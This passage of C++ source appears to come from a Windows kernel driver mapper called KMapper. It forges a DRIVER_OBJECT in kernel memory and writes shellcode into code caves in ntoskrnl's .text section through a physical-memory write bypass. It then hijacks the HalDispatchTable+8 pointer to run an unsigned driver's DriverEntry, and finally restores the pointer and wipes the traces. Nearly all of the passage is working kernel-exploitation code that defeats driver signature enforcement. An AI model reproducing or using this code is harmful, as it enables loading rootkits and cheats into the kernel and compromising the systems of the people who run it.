        if (!drvObjVA) {
            g_log(L"[-] pool alloc for DRIVER_OBJECT failed");
            return 0;
        }

        // zero the whole struct first
        std::vector<uint8_t> drvObj(DRVO_SIZE, 0);

        // Type = 4 (IO_TYPE_DRIVER), Size = 0x150
        *reinterpret_cast<int16_t*>(&drvObj[0x000]) = 4;
        *reinterpret_cast<int16_t*>(&drvObj[0x002]) = static_cast<int16_t>(DRVO_SIZE);
        // DriverStart = mapped image base
        *reinterpret_cast<uint64_t*>(&drvObj[0x018]) = driverBase;
        // DriverSize
        *reinterpret_cast<uint32_t*>(&drvObj[0x020]) = driverSize;

        if (!m_walker.WriteVirtual(drvObjVA, drvObj.data(), DRVO_SIZE)) {
            g_log(L"[-] DRIVER_OBJECT write failed");
            return 0;
        }

        wchar_t buf[128];
        wsprintfW(buf, L"[+] fake DRIVER_OBJECT: 0x%I64X", drvObjVA);
        g_log(buf);

        return drvObjVA;
    }

    NTSTATUS CallDriverEntry(uint64_t entryPoint, uint64_t driverBase, uint32_t driverSize) {
        uint64_t halDispatchTable = ResolveExportByName(m_ntExports, "HalDispatchTable");
        if (!halDispatchTable) return (NTSTATUS)0xC0000001;

        // allocate fake DRIVER_OBJECT, fall back to NULL on failure
        uint64_t drvObjVA = AllocFakeDriverObject(driverBase, driverSize);

        // code cave in .text (RX), 48 bytes
        uint64_t origHalEntry = 0;
        m_walker.ReadVirtual(halDispatchTable + 8, &origHalEntry, 8);
        uint64_t codeVA = 0;
        if (origHalEntry > m_ntoskrnlBase)
            codeVA = FindZeroRegion(origHalEntry & ~0xFFFULL, 48, 0x100000);
        if (!codeVA)
            codeVA = FindZeroRegion(m_ntoskrnlBase + 0x200000, 48, 0x600000);
        if (!codeVA)
            codeVA = FindZeroRegion(m_ntoskrnlBase + 0x1000, 48, 0x200000);
        if (!codeVA) { g_log(L"[-] no code cave for entry stub"); return (NTSTATUS)0xC0000001; }

        // data slot in .data (RW), 32 bytes
        uint64_t dataVA = FindZeroRegion(halDispatchTable, sizeof(ShellcodeData));
        if (!dataVA) { g_log(L"[-] no data slot for entry"); return (NTSTATUS)0xC0000001; }

        // write data to .data (writable)
        ShellcodeData sd{};
        sd.result = 0xFFFFFFFF;
        sd.pFunc  = entryPoint;
        sd.arg3   = drvObjVA;    // rcx = DriverObject
        sd.arg2   = 0;           // rdx = RegistryPath = NULL
        if (!m_walker.WriteVirtual(dataVA, &sd, sizeof(sd))) {
            g_log(L"[-] entry data write failed"); return (NTSTATUS)0xC0000001;
        }

        // write code to .text (via phys bypass)
        uint8_t code[48];
        BuildEntryCode(code, dataVA);
        if (!m_walker.WriteVirtual(codeVA, code, 48)) {
            g_log(L"[-] entry code write failed"); return (NTSTATUS)0xC0000001;
        }

        // swap HalDispatch+8, trigger, restore
        g_log(L"[*] triggering DriverEntry via NtQIP...");
        TriggerHalDispatch(halDispatchTable, codeVA);

        // read NTSTATUS from data block
        uint32_t ntstatus = 0xFFFFFFFF;
        m_walker.ReadVirtual(dataVA, &ntstatus, 4);

        // clean up both regions
        ShellcodeData zd{}; m_walker.WriteVirtual(dataVA, &zd, sizeof(zd));
        uint8_t zc[48]{}; m_walker.WriteVirtual(codeVA, zc, 48);

        return static_cast<NTSTATUS>(ntstatus);
    }
};

} // namespace KMapper
